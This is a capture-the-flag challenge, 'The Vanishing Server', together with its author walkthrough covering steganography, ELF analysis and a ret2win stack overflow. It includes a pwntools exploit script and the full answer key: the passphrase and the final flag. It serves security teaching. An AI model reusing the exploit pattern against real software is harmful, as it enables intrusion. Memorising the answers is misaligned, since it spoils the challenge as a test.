# The Vanishing Server

## Description

A server disappeared without leaving a trace.

Before the shutdown, a single image was recovered from the system. It
appears ordinary, but the server left behind more than what can be seen.

The original server is gone.

The only thing left is the evidence.

Can you recover what was hidden before it vanished?

## Challenge

You have been given:

``` text
final.jpg
```

Your objective is to investigate the image, recover the hidden artifact,
analyze it, and follow the trail until you find the final flag.

### Flag Format

``` text
WTF{...}
```

## Hints

> Not everything inside an image is visible.

> The recovered program was not meant to be trusted.

> A crash can sometimes reveal more than an error message.

## Intended Skills

-   Digital forensics
-   Metadata analysis
-   Steganography
-   ELF analysis
-   Reverse engineering
-   Stack-based memory corruption
-   Web investigation

## Rules

-   Do not brute-force external services.
-   Do not attack infrastructure outside the designated challenge
    environment.
-   Use only the provided artifact and the intended recovery interface.
-   The final flag follows the format `WTF{...}`.

## Story

The last system log recovered from the missing server contained only one
line:

``` text
[03:14:16] ARCHIVE STATUS: UNKNOWN
```

No backup was found.

No source code survived.

Only one image remained.

Somewhere inside that image, the server left behind its final trace.

**Find it.**

------------------------------------------------------------------------

# Solution / Walkthrough

> The following section is intended as an official solution or
> challenge-author walkthrough.

## 1. Inspect the Image Metadata

Run:

``` bash
exiftool final.jpg
```

The image contains two coordinate fragments in separate metadata comment
fields:

``` text
Comment       : 12.971313767768429
User Comment  : 79.16638644129465
```

Combine them as:

``` text
12.971313767768429, 79.16638644129465
```

These coordinates are an intentional clue in the challenge.

## 2. Extract the Hidden Binary

Check the steganographic payload:

``` bash
steghide info final.jpg
```

The embedded artifact is a binary file.

Extract it using the passphrase:

``` text
PRP
```

Command:

``` bash
steghide extract -sf final.jpg -p PRP
```

Expected output:

``` text
wrote extracted data to "recovery".
```

## 3. Identify the Binary

Run:

``` bash
file recovery
```

The output should identify an ELF executable.

Then perform basic reconnaissance:

``` bash
strings recovery
checksec --file=recovery
readelf -h recovery
objdump -d recovery
```

The binary contains an intentionally vulnerable stack input operation.

## 4. Analyze the Stack Overflow

The vulnerable function uses a stack buffer similar to:

``` c
char buffer[64];
```

while accepting substantially more input.

This creates a stack-based buffer overflow.

The intended technique is a `ret2win`-style control-flow hijack:

``` text
buffer
  ↓
saved stack data
  ↓
saved return address
  ↓
redirect execution
  ↓
hidden recovery function
```

Use GDB:

``` bash
gdb ./recovery
```

Generate a cyclic pattern:

``` bash
python3 -c 'from pwn import *; print(cyclic(200).decode())'
```

Run the program with the pattern and inspect the crash:

``` gdb
info registers
x/20gx $rsp
```

For the provided build, the expected offset is approximately:

``` text
64 bytes → buffer
8 bytes  → saved RBP
---------------------
72 bytes → saved RIP
```

Verify the exact offset against the compiled binary.

## 5. Locate the Recovery Function

For the unstripped author build:

``` bash
nm recovery | grep reveal_terminal
```

or:

``` bash
objdump -d recovery | grep -A20 reveal_terminal
```

The distributed challenge binary is stripped, so the symbol may not be
available by name. Use disassembly, strings, and cross-references to
locate the function that prints the recovery endpoint.

## 6. Build the Ret2win Payload

After confirming the offset and target address:

``` python
from pwn import *

context.binary = elf = ELF("./recovery", checksec=False)

offset = 72
target = 0xYOUR_REVEAL_TERMINAL_ADDRESS

payload = b"A" * offset
payload += p64(target)

io = process(elf.path)
io.sendlineafter(b"> ", payload)
io.interactive()
```

Replace the target address with the address found in the actual binary.

A successful exploit reaches the hidden recovery function.

## 7. Follow the Recovery Endpoint

The successful execution path prints a recovery endpoint similar to:

``` text
[+] MEMORY RECOVERY SUCCESSFUL
----------------------------------------
The local archive has been destroyed.

REMOTE RECOVERY CHANNEL:
http://YOUR-CTF-DOMAIN/terminal/

SESSION: 47
----------------------------------------
```

Open the supplied endpoint in a browser.

This leads to the fake recovery terminal.

## 8. Explore the Web Terminal

Start with:

``` text
help
```

Then:

``` text
ls
```

You should find:

``` text
readme.txt
logs
archive
```

Read the note:

``` text
cat readme.txt
```

It points toward the system logs.

List the logs:

``` text
ls logs
```

Then inspect the failure log:

``` text
cat logs/error.log
```

It points to the recovery archive.

List the archive:

``` text
ls archive
```

Read the recovered fragment:

``` text
cat archive/.fragment
```

Continue following the recovered information until the final archive
content reveals the flag.

## Complete Solve Chain

``` text
final.jpg
   │
   ├── exiftool
   │      └── coordinate fragments
   │
   └── steghide
          │
       password: PRP
          │
          ▼
       recovery
          │
       ELF analysis
          │
     Stack Overflow
          │
       ret2win
          │
          ▼
    Recovery Terminal
          │
       logs/archive
          │
          ▼
WTF{VANISHING_SERVER}
```

## Final Flag

``` text
WTF{VANISHING_SERVER}
```
